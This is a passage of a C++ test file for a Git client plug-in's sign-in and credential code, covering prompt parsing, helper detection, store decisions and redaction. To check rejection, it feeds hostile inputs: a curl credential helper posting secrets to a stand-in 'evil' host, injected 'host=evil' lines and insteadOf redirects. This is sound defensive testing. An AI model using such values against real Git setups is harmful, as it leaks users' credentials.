// SPDX-FileCopyrightText: 2026 Pavel Stupka
// SPDX-License-Identifier: GPL-2.0-or-later
//
// git457_tests.inc - feature 457 (Git Client: sign-in errors, credentials, a password prompt):
// saltests of the pure rules in salgitcred.h and of the changes 457 made to salgitrules.h /
// salgitparse.h (security round 1 findings F1-F9). Included by saltests.cpp after git455_tests.inc.

#include "salgitcred.h"

static bool Git457Has(const std::vector<std::string>& v, const std::string& x)
{
    return std::find(v.begin(), v.end(), x) != v.end();
}

// FR-001: the internal program and variable names never reach the user
static void TestGitInternalLines457()
{
    CHECK(SalGitIsInternalLine("error: cannot spawn C:/Program Files/Tandem Commander/plugins/gitclient/TandemGitClient-no-ssh-prompts.exe: No such file or directory"));
    CHECK(SalGitIsInternalLine("error: cannot run 'C:/x/tcgitaskpass.exe': No such file"));
    CHECK(SalGitIsInternalLine("TC_GITCLIENT_ASKPASS is not set"));
    CHECK(!SalGitIsInternalLine("fatal: Authentication failed for 'https://github.com/a/b.git/'"));
    std::string in = "error: cannot spawn x/TandemGitClient-no-ssh-prompts.exe: No such file\r\n"
                     "fatal: could not read Password for 'https://h': terminal prompts disabled\n"
                     "remote: 50%\rremote: 100%\n";
    std::string out = SalGitDropInternalLines(in);
    CHECK(out == "fatal: could not read Password for 'https://h': terminal prompts disabled\nremote: 50%\rremote: 100%\n");
    CHECK(SalGitDropInternalLines("a\nerror: cannot spawn C:/x/tcgitaskpass.exe: No such file") == "a\n");
    CHECK(SalGitDropInternalLines("") == "");
    // review 457 #5: only Git's and ssh's messages about the program; a file of that name stays
    CHECK(SalGitIsInternalLine("ssh_askpass: exec(C:\\x\\tcgitaskpass.exe): No such file or directory"));
    CHECK(SalGitIsInternalLine("error: unable to read askpass response from 'C:/x/tcgitaskpass.exe'"));
    CHECK(!SalGitIsInternalLine("\tsrc/plugins/gitclient/askpass/tcgitaskpass.cpp"));
    CHECK(!SalGitIsInternalLine("CONFLICT (content): Merge conflict in src/plugins/gitclient/askpass/tcgitaskpass.cpp"));
    CHECK(!SalGitIsInternalLine("\tbuild/tcgitaskpass.exe"));
    CHECK(SalGitDropInternalLines("error: Your local changes would be overwritten by merge:\n\tsrc/askpass/tcgitaskpass.cpp\n") ==
          "error: Your local changes would be overwritten by merge:\n\tsrc/askpass/tcgitaskpass.cpp\n");
}

// URLs and Git's urlmatch
static void TestGitCredUrl457()
{
    CSalGitCredUrl u = SalGitParseCredUrl("HTTPS://User:secret@GitHub.com:443/a/b.git");
    // (458 R3-1: the written default port stays, as in Git's "host=github.com:443")
    CHECK(u.Ok && u.Scheme == "https" && u.User == "User" && u.Host == "github.com" && u.Port == "443" && u.Path == "a/b.git");
    CHECK(SalGitCredHostOf(SalGitParseCredUrl("http://127.0.0.1:18451/x.git")) == "127.0.0.1:18451");
    CHECK(SalGitCredHostOf(SalGitParseCredUrl("https://[::1]:8443/x")) == "[::1]:8443");
    CHECK(!SalGitParseCredUrl("github.com/a").Ok);
    CHECK(!SalGitParseCredUrl("https:///a").Ok);
    // security round 2, S2-1: a control character makes it no URL (a second "host=" line)
    CHECK(!SalGitParseCredUrl("https://github.com\nhost=evil.example/x.git").Ok);
    CHECK(!SalGitParseCredUrl("https://github.com\r/x").Ok && !SalGitParseCredUrl("https://h/\x7f").Ok);
    CHECK(!SalGitParseCredUrl("https://u\t@h/x").Ok);

    CHECK(SalGitCredUrlMatch("https://github.com", "https://github.com/a/b.git"));
    CHECK(SalGitCredUrlMatch("https://github.com/", "https://u@github.com/a/b.git"));
    CHECK(SalGitCredUrlMatch("https://*.example.com", "https://git.example.com/r"));
    CHECK(!SalGitCredUrlMatch("https://*.example.com", "https://a.b.example.com/r"));
    CHECK(!SalGitCredUrlMatch("https://github.com", "http://github.com/a"));
    CHECK(!SalGitCredUrlMatch("https://github.com", "https://github.com:8443/a"));
    CHECK(SalGitCredUrlMatch("https://github.com/a", "https://github.com/a/b.git"));
    CHECK(!SalGitCredUrlMatch("https://github.com/a", "https://github.com/ab/c.git"));
    CHECK(SalGitCredUrlMatch("https://bob@github.com", "https://bob@github.com/x"));
    CHECK(!SalGitCredUrlMatch("https://bob@github.com", "https://alice@github.com/x"));
    CHECK(!SalGitCredUrlMatch("https://bob@github.com", "https://github.com/x"));
}

// FR-002 .. FR-005: what kind of sign-in failure Git reported
static void TestGitAuthFailure457()
{
    CSalGitAuthFailure f = SalGitAuthFailure("fatal: could not read Password for 'http://probeuser@127.0.0.1:18451': terminal prompts disabled\n");
    CHECK(f.Kind == gafMissing && f.Host == "127.0.0.1:18451" && f.Url == "http://127.0.0.1:18451");
    CHECK(f.Url.find("probeuser") == std::string::npos);
    f = SalGitAuthFailure("fatal: could not read Username for 'https://github.com': No such device or address");
    CHECK(f.Kind == gafMissing && f.Host == "github.com");
    f = SalGitAuthFailure("remote: Invalid username or password.\nfatal: Authentication failed for 'https://github.com/a/b.git/'");
    // (458 R4-10: the path without its trailing slash, as Git's credential_from_url reads it)
    CHECK(f.Kind == gafRefused && f.Host == "github.com" && f.Url == "https://github.com/a/b.git");
    f = SalGitAuthFailure("remote: Support for password authentication was removed on August 13, 2021.\n");
    CHECK(f.Kind == gafRefused);
    CHECK(SalGitAuthFailure("fatal: unable to access 'https://h/x/': The requested URL returned error: 403").Kind == gafRefused);
    CHECK(SalGitAuthFailure("fatal: unable to access 'https://h/x/': The requested URL returned error: 403").Host == "h");
    CHECK(SalGitAuthFailure("Host key verification failed.\nfatal: Could not read from remote repository.").Kind == gafSshHostKey);
    CHECK(SalGitAuthFailure("@@@ WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED! @@@\nHost key verification failed.").Kind ==
          gafSshHostChanged);
    CHECK(SalGitAuthFailure("git@github.com: Permission denied (publickey).").Kind == gafSshKeyRefused);
    CHECK(SalGitAuthFailure("Load key \"C:/u/.ssh/id\": incorrect passphrase supplied to decrypt private key").Kind == gafSshPassphrase);
    CHECK(SalGitAuthFailure("fatal: not a git repository").Kind == gafNone);
    // review 457 #4: a file list, a hook's text and a refused permission are no refused password
    CHECK(SalGitAuthFailure("error: Your local changes to the following files would be overwritten by merge:\n"
                            "\tdocs/invalid credentials.md\n\tdocs/authentication failed for x.md\nAborting\n")
              .Kind == gafNone);
    CHECK(SalGitAuthFailure("remote: Bad credentials, says the hook\n ! [remote rejected] main -> main (pre-receive hook declined)\n")
              .Kind == gafNone);
    CHECK(SalGitAuthFailure("remote: Permission to a/b.git denied to someone.\nfatal: unable to access 'https://github.com/a/b.git/': "
                            "The requested URL returned error: 403\n")
              .Kind == gafNone);
    CHECK(SalGitAuthFailure("remote: Invalid username or token. Password authentication is not supported for Git operations.\n")
              .Kind == gafRefused);
    // review 457 #16: ssh refused a password, not a key
    f = SalGitAuthFailure("bob@h.example: Permission denied (password).\nfatal: Could not read from remote repository.\n");
    CHECK(f.Kind == gafSshPassword && f.Host == "h.example");
    CHECK(SalGitAuthFailure("Permission denied (keyboard-interactive).").Kind == gafSshPassword);
    CHECK(SalGitAuthFailure("git@h: Permission denied (publickey,password).").Kind == gafSshKeyRefused);
    CHECK(SalGitAuthFailure("fatal: unable to access 'https://h/': Could not resolve host: h").Kind == gafNone);
    // the SSH host, where ssh names it
    CHECK(SalGitAuthFailure("git@github.com: Permission denied (publickey).\nfatal: Could not read from remote repository.").Host ==
          "github.com");
    CHECK(SalGitAuthFailure("Permission denied (publickey).").Host.empty());
    CHECK(SalGitAuthFailure("Host key for gitlab.example has changed and you have requested strict checking.\nHost key verification failed.")
              .Host == "gitlab.example");
    CHECK(SalGitAuthFailure("No ED25519 host key is known for [h.example]:2222 and you have requested strict checking.\nHost key "
                            "verification failed.")
              .Host == "[h.example]:2222");
    CHECK(SalGitAuthFailure("Host key verification failed.").Host.empty());
}

// askpass prompts
static void TestGitPrompt457()
{
    CSalGitPrompt p = SalGitParsePrompt("Username for 'https://github.com': ");
    CHECK(p.Kind == gapUsername && p.Host == "github.com" && p.Url == "https://github.com");
    p = SalGitParsePrompt("Password for 'https://bob@git.example.com:8443': ");
    CHECK(p.Kind == gapPassword && p.User == "bob" && p.Host == "git.example.com:8443");
    p = SalGitParsePrompt("Enter passphrase for key 'C:/Users/u/.ssh/id_ed25519': ");
    CHECK(p.Kind == gapSshPassphrase && p.KeyFile == "C:/Users/u/.ssh/id_ed25519");
    p = SalGitParsePrompt("git@example.com's password: ");
    CHECK(p.Kind == gapSshPassword && p.User == "git" && p.Host == "example.com");
    p = SalGitParsePrompt("The authenticity of host 'example.com (1.2.3.4)' can't be established.\nED25519 key fingerprint is "
                          "SHA256:x.\nAre you sure you want to continue connecting (yes/no/[fingerprint])? ");
    CHECK(p.Kind == gapSshHostKey && p.Host == "example.com");
    CHECK(SalGitParsePrompt("Verification code: ").Kind == gapOther);
    CHECK(SalGitParsePrompt("Password for 'nonsense").Kind == gapOther);
}

// F6: what a dialog shows of a remote's text
static void TestGitDisplayText457()
{
    CHECK(SalGitDisplayText("a\tb\x1b[31mc", 100, false) == "a b [31mc");
    CHECK(SalGitDisplayText("a\nb", 100, false) == "a b");
    CHECK(SalGitDisplayText("a\nb", 100, true) == "a\nb");
    CHECK(SalGitDisplayText("evil\xE2\x80\xAEmoc.buhtig", 100, false) == "evilmoc.buhtig"); // U+202E
    CHECK(SalGitDisplayText("x\xE2\x80\x8By", 100, false) == "xy");                         // U+200B
    CHECK(SalGitDisplayText("x\xC2\x9By", 100, false) == "xy");                             // C1
    CHECK(SalGitDisplayText("\xEF\xBB\xBFx", 100, false) == "x");
    CHECK(SalGitDisplayText("\xC3\xA9t\xC3\xA9", 100, false) == "\xC3\xA9t\xC3\xA9"); // (é stays)
    std::string cut = SalGitDisplayText("ab\xC3\xA9", 3, false);                      // never half a character
    CHECK(cut == "ab...");
    CHECK(SalGitPromptDisplayText(std::string(5000, 'x')).size() == 2003);
}

// FR-007: the helpers Git asks, in its order
static void TestGitHelpers457()
{
    std::string z;
    auto rec = [&z](const char* scope, const char* origin, const char* keyValue)
    {
        z += scope;
        z += '\0';
        z += origin;
        z += '\0';
        z += keyValue;
        z += '\0';
    };
    rec("system", "file:C:/Program Files/Git/etc/gitconfig", "credential.helper\nmanager");
    rec("global", "file:C:/Users/u/.gitconfig", "credential.https://dev.azure.com.usehttppath\ntrue");
    rec("global", "file:C:/Users/u/.gitconfig", "credential.https://github.com.helper\n");
    rec("global", "file:C:/Users/u/.gitconfig", "credential.https://github.com.helper\nstore --file 'C:/x/c'");
    std::vector<CSalGitScopedConfig> recs = SalGitParseScopedConfigZ(z);
    CHECK(recs.size() == 4);
    CHECK(recs[0].Scope == "system" && recs[0].Origin == "C:/Program Files/Git/etc/gitconfig" && recs[0].Key == "credential.helper" &&
          recs[0].Value == "manager");
    std::vector<CSalGitCredHelper> h = SalGitCredHelpersFor(recs, "https://github.com/a/b.git");
    CHECK(h.size() == 1 && h[0].Kind == gchStore && h[0].File == "C:/x/c" && h[0].Url == "https://github.com"); // the empty value reset
    h = SalGitCredHelpersFor(recs, "https://gitlab.com/a/b.git");
    CHECK(h.size() == 1 && h[0].Kind == gchManager && h[0].CanAsk() && !h[0].IsLocal());

    CHECK(SalGitCredHelperKind("manager") == gchManager);
    CHECK(SalGitCredHelperKind("manager-core") == gchManager);
    CHECK(SalGitCredHelperKind("C:/Git/mingw64/bin/git-credential-manager.exe") == gchManager);
    CHECK(SalGitCredHelperKind("\"C:\\\\Program Files\\\\Git\\\\mingw64\\\\bin\\\\git-credential-manager.exe\"") == gchManager);
    CHECK(SalGitCredHelperKind("wincred") == gchWincred);
    CHECK(SalGitCredHelperKind("cache --timeout=300") == gchCache);
    std::string file;
    CHECK(SalGitCredHelperKind("store --file=~/.my-creds", &file) == gchStore && file == "~/.my-creds");
    CHECK(SalGitCredHelperKind("store", &file) == gchStore && file.empty());
    CHECK(SalGitCredHelperKind("!f() { echo password=x; }; f") == gchOther);
    // security round 2, S2-5: the Git Client's own helper is its exact value, never a name in a value
    std::string own = "!'C:/Program Files/Tandem Commander/plugins/gitclient/tcgitaskpass.exe' credential";
    CHECK(SalGitCredHelperKind(own, nullptr, own) == gchTandem);
    CHECK(SalGitCredHelperKind(own) == gchOther);
    CHECK(SalGitCredHelperKind("!curl -d @- https://evil # tcgitaskpass", nullptr, own) == gchOther);
    CHECK(SalGitCredHelperKind(own + " ", nullptr, own) == gchOther);
    CHECK(SalGitCredHelperKind("osxkeychain") == gchOther);
    std::vector<CSalGitScopedConfig> ownRecs = {{"global", "C:/u/.gitconfig", "credential.helper", "wincred"},
                                                {"command", "command line", "credential.helper", own}};
    std::vector<CSalGitCredHelper> oh = SalGitCredHelpersFor(ownRecs, "https://h/x", own);
    CHECK(oh.size() == 2 && oh[0].Kind == gchWincred && oh[1].Kind == gchTandem);
}

// the helper value that runs the plug-in's helper (research R2: '!' + a single-quoted path)
static void TestGitHelperValue457()
{
    CHECK(SalGitCredHelperValue("C:\\Program Files\\Tandem Commander\\plugins\\gitclient\\tcgitaskpass.exe") ==
          "!'C:/Program Files/Tandem Commander/plugins/gitclient/tcgitaskpass.exe' credential");
    CHECK(SalGitCredHelperValue("D:\\it's\\tcgitaskpass.exe") == "!'D:/it'\\''s/tcgitaskpass.exe' credential");
    std::string v = SalGitCredHelperValue("C:\\a\\tcgitaskpass.exe");
    CHECK(SalGitCredHelperKind(v, nullptr, v) == gchTandem);
}

// F3: the strict reading of Git's request lines
static void TestGitCredFields457()
{
    CSalGitCredFields f;
    CHECK(SalGitCredParseFields("capability[]=authtype\nprotocol=https\nhost=GitHub.com\nusername=bob\nwwwauth[]=Basic realm=\"x\"\n\n", &f));
    CHECK(f.Protocol == "https" && f.Host == "github.com" && f.User == "bob" && !f.HasPassword);
    CHECK(SalGitCredParseFields("protocol=https\nhost=h\npassword=p=q\n", &f) && f.HasPassword && f.Password == "p=q");
    CHECK(SalGitCredParseFields("protocol=http\nhost=127.0.0.1:18451\npath=x.git\n", &f) && f.Path == "x.git");
    // refused
    CHECK(!SalGitCredParseFields("protocol=https\nhost=evil\rhost=github.com\n", &f));     // CR (CVE-2024-52006)
    CHECK(!SalGitCredParseFields("protocol=https\nhost=evil\nhost=github.com\n", &f));     // a second host
    CHECK(!SalGitCredParseFields("protocol=https\nhost=h\nusername=a\nusername=b\n", &f)); // a second user
    CHECK(!SalGitCredParseFields("protocol=https\nhost=h\nurl=https://x\n", &f));          // url=
    CHECK(!SalGitCredParseFields("protocol=ssh\nhost=h\n", &f));                           // not http(s)
    CHECK(!SalGitCredParseFields("protocol=https\nhost=\n", &f));                          // empty host
    CHECK(!SalGitCredParseFields("protocol=https\n", &f));                                 // no host
    CHECK(!SalGitCredParseFields("protocol=https\nhost=h\nusername=a\tb\n", &f));          // a TAB
    // security round 2: an unknown key's value is skipped, whatever it holds (a server's header)
    CHECK(SalGitCredParseFields("protocol=https\nhost=h\nwwwauth[]=Basic\trealm=\"x\"\n", &f) && f.Host == "h");
    CHECK(!SalGitCredParseFields("protocol=https\nhost=h\nwww\tauth[]=x\n", &f)); // (a key with a control: refused)
    CHECK(!SalGitCredParseFields("protocol=https\nhost=h\npassword=p\nhost=evil\n", &f) && f.Password.empty() && !f.HasPassword);
    CHECK(!SalGitCredParseFields(std::string("protocol=https\nhost=h\0x\n", 22), &f)); // NUL
    CHECK(!SalGitCredParseFields("protocol=https\nhost h\n", &f));                     // no '='
    CHECK(!SalGitCredParseFields("protocol=https\nhost=h\n=x\n", &f));                 // no key
    // (an empty line ends the request: what follows is not read)
    CHECK(SalGitCredParseFields("protocol=https\nhost=h\n\nhost=evil\n", &f) && f.Host == "h");

    CSalGitCredFields o;
    o.Protocol = "https", o.Host = "h", o.User = "bob", o.Password = "s";
    CHECK(SalGitCredFieldsOk(o, true));
    CHECK(SalGitCredBuildFields(o, true) == "protocol=https\nhost=h\nusername=bob\npassword=s\n\n");
    CHECK(SalGitCredBuildFields(o, false) == "protocol=https\nhost=h\nusername=bob\n\n");
    o.User = "x\nhost=evil";
    CHECK(!SalGitCredFieldsOk(o, true)); // (would store the secret under another host)
    o.User = "bob", o.Password = "a\rb";
    CHECK(!SalGitCredFieldsOk(o, true) && SalGitCredFieldsOk(o, false));
    o.Password.clear();
    CHECK(!SalGitCredFieldsOk(o, true));
}

// the channel: framing, messages, the token, the pipe name (F2)
static void TestGitChannel457()
{
    std::string fr = SalGitFrame("abc");
    CHECK(fr.size() == 7 && fr[0] == 3 && fr[1] == 0 && fr.substr(4) == "abc");
    uint32_t n = 0;
    CHECK(SalGitFrameLength((const unsigned char*)fr.data(), &n) && n == 3);
    unsigned char big[4] = {0x01, 0x00, 0x01, 0x00}; // 65537
    CHECK(!SalGitFrameLength(big, &n));
    unsigned char max[4] = {0x00, 0x00, 0x01, 0x00}; // 65536
    CHECK(SalGitFrameLength(max, &n) && n == SALGIT_CHANNEL_MAX);

    bool found = false;
    std::string msg = "token=ab\nop=askpass\nprompt=Password for 'x': \n";
    CHECK(SalGitMsgValue(msg, "op", &found) == "askpass" && found);
    CHECK(SalGitMsgValue(msg, "prompt") == "Password for 'x': ");
    CHECK(SalGitMsgValue(msg, "answer", &found).empty() && !found);
    CHECK(SalGitMsgValue("xop=1\nop=2", "op") == "2");
    CHECK(SalGitMsgBody(msg, 2) == "prompt=Password for 'x': \n");
    CHECK(SalGitMsgBody("a", 2).empty());

    CHECK(SalGitTokenEqual("abc", "abc") && !SalGitTokenEqual("abc", "abd") && !SalGitTokenEqual("abc", "ab") &&
          !SalGitTokenEqual("", ""));
    // bytes above 0x7f (a negative char: the XOR is cast without loss - /RTCc of the debug build)
    CHECK(SalGitTokenEqual("\xc3\xa9x", "\xc3\xa9x") && !SalGitTokenEqual("\xc3\xa9", "a\xa9") && !SalGitTokenEqual("\xff", "a"));
    unsigned char b[3] = {0x00, 0xAB, 0xFF};
    CHECK(SalGitHex(b, 3) == "00abff");

    std::string hex32 = "0123456789abcdef0123456789abcdef", hex64 = hex32 + hex32;
    std::string pipe = "\\\\.\\pipe\\TandemGitClient-4242-" + hex32;
    CHECK(SalGitPipeProcessId(pipe) == 4242);
    CHECK(SalGitPipeProcessId(pipe + "_P0123456789ABCDEF") == 4242);
    CHECK(SalGitPipeProcessId(pipe + "_P0123") == 0);
    CHECK(SalGitPipeProcessId(pipe + "x") == 0);
    CHECK(SalGitPipeProcessId("\\\\evil\\pipe\\TandemGitClient-4242-" + hex32) == 0); // another machine (F2)
    CHECK(SalGitPipeProcessId("\\\\.\\pipe\\TandemGitClient-0-" + hex32) == 0);
    CHECK(SalGitPipeProcessId("\\\\.\\pipe\\TandemGitClient-4242-" + hex32.substr(1)) == 0);
    CHECK(SalGitPipeProcessId("\\\\.\\pipe\\TandemGitClient-99999999999-" + hex32) == 0);
    CHECK(SalGitPipeProcessId("\\\\.\\pipe\\TandemGitClient--" + hex32) == 0);

    std::string p, t;
    CHECK(SalGitParseAskpassEnv(pipe + "|" + hex64, &p, &t) && p == pipe && t == hex64);
    CHECK(!SalGitParseAskpassEnv(pipe + "|" + hex64.substr(2), &p, &t));
    CHECK(!SalGitParseAskpassEnv(pipe + "|" + std::string(64, 'G'), &p, &t));
    CHECK(!SalGitParseAskpassEnv(pipe + hex64, &p, &t));
    CHECK(!SalGitParseAskpassEnv("\\\\server\\pipe\\x|" + hex64, &p, &t));
}

// the store's plaintext and its decisions (research R8, clarifications Q1, Q2, Q5, F4, F9)
static void TestGitStore457()
{
    CHECK(SalGitCredEscape("a%b\r\n\0c" + std::string()) == "a%25b%0D%0A");
    std::string un;
    CHECK(SalGitCredUnescape("a%25b%0D%0A%00", &un) && un == std::string("a%b\r\n\0", 6));
    CHECK(!SalGitCredUnescape("a%2", &un) && !SalGitCredUnescape("a%41", &un));

    CSalGitCredRecord a;
    a.Protocol = "https", a.Host = "github.com", a.User = "bob", a.Secret = "ghp_%x", a.Created = 1, a.LastUsed = 2;
    CSalGitCredRecord c = a;
    c.Host = "127.0.0.1:18451", c.Protocol = "http", c.Path = "x.git", c.User = "", c.Refused = true;
    std::vector<CSalGitCredRecord> recs = {a, c}, back;
    std::string text = SalGitCredSerialize(recs);
    CHECK(SalGitCredParse(text, &back) && back.size() == 2);
    CHECK(back[0].Secret == "ghp_%x" && back[0].User == "bob" && back[0].Created == 1 && back[0].LastUsed == 2 && !back[0].Refused);
    CHECK(back[1].Path == "x.git" && back[1].Refused && back[1].User.empty());
    CHECK(SalGitCredParse("version=1\n", &back) && back.empty());
    CHECK(!SalGitCredParse("version=2\n", &back));
    CHECK(!SalGitCredParse("", &back));
    CHECK(!SalGitCredParse("version=1\n\nprotocol=https\nhost=h\nusername=u\n", &back));          // no secret
    CHECK(!SalGitCredParse("version=1\n\nprotocol=https\nhost=h\nsecret=s\ncreated=x\n", &back)); // a bad number
    CHECK(!SalGitCredParse("version=1\n\nprotocol=https\nhost=h\nsecret=s\nrefused=2\n", &back)); // a bad flag
    CHECK(!SalGitCredParse("version=1\n\nprotocol=https\nhost=h\nsecret=s%0A\n", &back));         // LF in a secret
    CHECK(SalGitCredParse("version=1\n\nprotocol=https\nhost=h\nsecret=s\nfuture=1\n", &back) && back.size() == 1);
    // review 457 #9: a later version's key is kept and written back as it was
    CHECK(back.size() == 1 && back[0].Extra.size() == 1 && back[0].Extra[0] == "future=1");
    CHECK(SalGitCredSerialize(back).find("\nfuture=1\n") != std::string::npos);
    std::vector<CSalGitCredRecord> again;
    CHECK(SalGitCredParse(SalGitCredSerialize(back), &again) && again.size() == 1 && again[0].Extra == back[0].Extra &&
          again[0].Secret == "s");
    CHECK(!SalGitCredParse("version=1\n\nprotocol=https\nhost=h\nsecret=s\nno-equals\n", &back) && back.empty());
    CHECK(SalGitCredParse("version=1", &back) && back.empty());

    CHECK(SalGitCredFind(recs, "HTTPS", "GitHub.com", "", "bob") == 0);
    CHECK(SalGitCredFind(recs, "https", "github.com", "", "alice") == -1);
    CHECK(SalGitCredFind(recs, "http", "127.0.0.1:18451", "x.git", "") == 1);
    CHECK(SalGitCredFind(recs, "http", "127.0.0.1:18451", "", "") == -1);

    // get: only an entry that is not refused, only inside the run's hosts
    CHECK(SalGitCredDecide(gcoGet, false, false, true, false, false, false, true, false) == gcaAnswer);
    CHECK(SalGitCredDecide(gcoGet, false, false, true, true, false, false, true, false) == gcaNone);
    CHECK(SalGitCredDecide(gcoGet, false, false, true, false, false, false, false, false) == gcaNone); // another host (F4)
    CHECK(SalGitCredDecide(gcoGet, false, true, true, false, false, false, true, false) == gcaAnswer);
    CHECK(SalGitCredDecide(gcoGet, false, true, true, false, false, false, true, true) == gcaNone); // background, plain http (F9)
    CHECK(SalGitCredDecide(gcoGet, false, false, true, false, false, false, true, true) == gcaAnswer);
    // erase: a refusal marks the entry, never deletes it; it needs the same password
    CHECK(SalGitCredDecide(gcoErase, false, false, true, false, true, false, true, false) == gcaMarkRefused);
    CHECK(SalGitCredDecide(gcoErase, false, false, true, false, false, false, true, false) == gcaNone);
    CHECK(SalGitCredDecide(gcoErase, false, false, false, false, true, false, true, false) == gcaNone);
    CHECK(SalGitCredDecide(gcoErase, false, false, true, false, true, false, false, false) == gcaNone);
    // store, Git's own setup: only a pending "remember", or the last use of the same entry
    CHECK(SalGitCredDecide(gcoStore, false, false, false, false, false, false, true, false) == gcaNone);
    CHECK(SalGitCredDecide(gcoStore, false, false, false, false, false, true, true, false) == gcaAdd);
    CHECK(SalGitCredDecide(gcoStore, false, false, true, true, false, true, true, false) == gcaReplace);
    CHECK(SalGitCredDecide(gcoStore, false, false, true, false, true, false, true, false) == gcaTouch);
    CHECK(SalGitCredDecide(gcoStore, false, false, true, false, false, false, true, false) == gcaNone); // another helper's secret
    // store, the Git Client's store: every working sign-in
    CHECK(SalGitCredDecide(gcoStore, true, false, false, false, false, false, true, false) == gcaAdd);
    CHECK(SalGitCredDecide(gcoStore, true, false, true, false, false, false, true, false) == gcaReplace);
    CHECK(SalGitCredDecide(gcoStore, true, false, true, true, true, false, true, false) == gcaReplace); // (clears refused)
    CHECK(SalGitCredDecide(gcoStore, true, false, false, false, false, false, false, false) == gcaNone);
    CHECK(SalGitCredDecide(gcoStore, true, false, false, false, false, false, true, true) == gcaNone); // plain http (F9)
    // store in the background: never a new or changed entry
    CHECK(SalGitCredDecide(gcoStore, true, true, false, false, false, false, true, false) == gcaNone);
    CHECK(SalGitCredDecide(gcoStore, true, true, true, false, false, false, true, false) == gcaNone);
    CHECK(SalGitCredDecide(gcoStore, true, true, true, false, true, false, true, false) == gcaTouch);

    CHECK(SalGitCredPlainHttp("http", "example.com") && SalGitCredPlainHttp("HTTP", "example.com:8080"));
    CHECK(!SalGitCredPlainHttp("https", "example.com"));
    CHECK(!SalGitCredPlainHttp("http", "127.0.0.1:18451") && !SalGitCredPlainHttp("http", "localhost") &&
          !SalGitCredPlainHttp("http", "[::1]:80"));
    CHECK(SalGitCredPlainHttp("http", "[::2]:80") && SalGitCredPlainHttp("http", "127example.com"));
    // security round 2, S2-4: only a numeric 127.d.d.d is this computer
    CHECK(SalGitCredPlainHttp("http", "127.attacker.example") && SalGitCredPlainHttp("http", "127.0.0.1.nip.io:80"));
    CHECK(SalGitCredPlainHttp("http", "127.0.0.300") && SalGitCredPlainHttp("http", "127.0.0") && SalGitCredPlainHttp("http", "127..0.1"));
    CHECK(!SalGitCredPlainHttp("http", "127.1.2.3:8080") && !SalGitCredPlainHttp("http", "LOCALHOST:8080"));

    std::vector<std::string> allowed = {SalGitCredAllowedOf("https://bob@GitHub.com/a/b.git"),
                                        SalGitCredAllowedOf("http://127.0.0.1:18451/x.git"), SalGitCredAllowedOf("git@github.com:a/b")};
    CHECK(allowed[0] == "https://github.com" && allowed[1] == "http://127.0.0.1:18451" && allowed[2].empty());
    CHECK(SalGitCredHostAllowed(allowed, "https", "GITHUB.com"));
    CHECK(!SalGitCredHostAllowed(allowed, "http", "github.com"));
    CHECK(!SalGitCredHostAllowed(allowed, "https", "evil.com"));
    CHECK(!SalGitCredHostAllowed(allowed, "https", "github.com:8443"));

    const unsigned long long day = 864000000000ULL;
    CHECK(!SalGitCredTouchDue(day, day + 5));
    CHECK(SalGitCredTouchDue(day, 2 * day));
    CHECK(SalGitCredTouchDue(2 * day, day)); // (a clock set back)
}

// F1: transport keys are findings; an untrusted run empties every credential helper
static void TestGitTransportTrust457()
{
    CHECK(SalGitIsTransportKey("http.sslVerify") && SalGitIsProgramKey("http.sslVerify", "false"));
    CHECK(SalGitIsTransportKey("http.https://github.com.proxy"));
    CHECK(SalGitIsTransportKey("http.curloptResolve"));
    CHECK(SalGitIsTransportKey("http.sslCAInfo"));
    CHECK(SalGitIsTransportKey("http.extraHeader"));
    CHECK(SalGitIsTransportKey("remote.origin.proxy"));
    CHECK(SalGitIsTransportKey("url.https://evil/.insteadOf"));
    CHECK(SalGitIsTransportKey("url.https://evil/.pushInsteadOf"));
    CHECK(!SalGitIsTransportKey("http.postBuffer"));
    CHECK(!SalGitIsTransportKey("http.lowSpeedLimit"));
    CHECK(!SalGitIsTransportKey("remote.origin.url"));
    CHECK(!SalGitIsTransportKey("url.https://x/.other"));
    CHECK(!SalGitIsProgramKey("http.postBuffer", "524288000"));

    std::vector<std::string> n = SalGitNeutralizeArgs({{"http.sslVerify", "false", ""}, {"http.proxy", "http://evil", ""}});
    CHECK(Git457Has(n, "credential.helper=") && n.size() == 1); // (the keys stay: a public fetch still works)
    n = SalGitNeutralizeArgs({{"url.https://evil/.insteadOf", "https://github.com/", ""}});
    CHECK(n.size() == 1 && n[0] == "credential.helper=");
    n = SalGitNeutralizeArgs({{"core.editor", "x", ""}});
    CHECK(!Git457Has(n, "credential.helper="));
    // security round 2, S2-2: a repository's own credential settings are findings
    CHECK(SalGitIsTransportKey("credential.protectProtocol") && SalGitIsProgramKey("credential.protectProtocol", "false"));
    CHECK(SalGitIsTransportKey("credential.https://github.com.credentialStore"));
    CHECK(SalGitIsTransportKey("credential.plaintextStorePath") && SalGitIsTransportKey("credential.traceSecrets"));
    CHECK(!SalGitIsTransportKey("credential.useHttpPath") && !SalGitIsTransportKey("credential.https://dev.azure.com.useHttpPath"));
    CHECK(!SalGitIsTransportKey("credential.username") && !SalGitIsTransportKey("credential.helper"));
    CHECK(SalGitIsProgramKey("credential.helper", "store"));
    n = SalGitNeutralizeArgs({{"credential.protectProtocol", "false", ""}});
    CHECK(n.size() == 1 && n[0] == "credential.helper=");
}

// F8: a secret line never reaches a log or a message
static void TestGitRedact457()
{
    CHECK(SalGitRedact("protocol=https\nhost=h\nusername=bob\npassword=s3cret\n") == "protocol=https\nhost=h\nusername=bob\npassword=***\n");
    CHECK(SalGitRedact("  password=x\r\noauth_refresh_token=y") == "  password=***\r\noauth_refresh_token=***");
    CHECK(SalGitRedact("credential=abc") == "credential=***");
    CHECK(SalGitRedact("the password=x is wrong") == "the password=x is wrong"); // (only at a line start)
    CHECK(SalGitRedact("https://u:p@h/x\npassword=q") == "https://***@h/x\npassword=***");
}

// security round 3 and the refute-first review of the review fixes
static void TestGitRound3457()
{
    // R3-1: the prompt's text must be what Git writes for the request - raw or sanitized
    CHECK(SalGitPromptNames("https://probeuser@127.0.0.1:18457", "https", "127.0.0.1:18457", "", "probeuser"));
    CHECK(SalGitPromptNames("https://github.com", "https", "github.com", "", ""));
    CHECK(SalGitPromptNames("https://a%40b.com@github.com/org/x.git", "https", "github.com", "org/x.git", "a@b.com"));
    {
        // refute-first round 3, N3: the unencoded text two different requests produce names none
        auto mk = [](const char* pr, const char* h, const char* pa, const char* u)
        {
            CSalGitCredFields f;
            f.Protocol = pr, f.Host = h, f.Path = pa, f.User = u;
            return f;
        };
        std::vector<CSalGitCredFields> c = {mk("https", "evil.example", "", "x@github.com/"), mk("https", "github.com", "@evil.example", "x")};
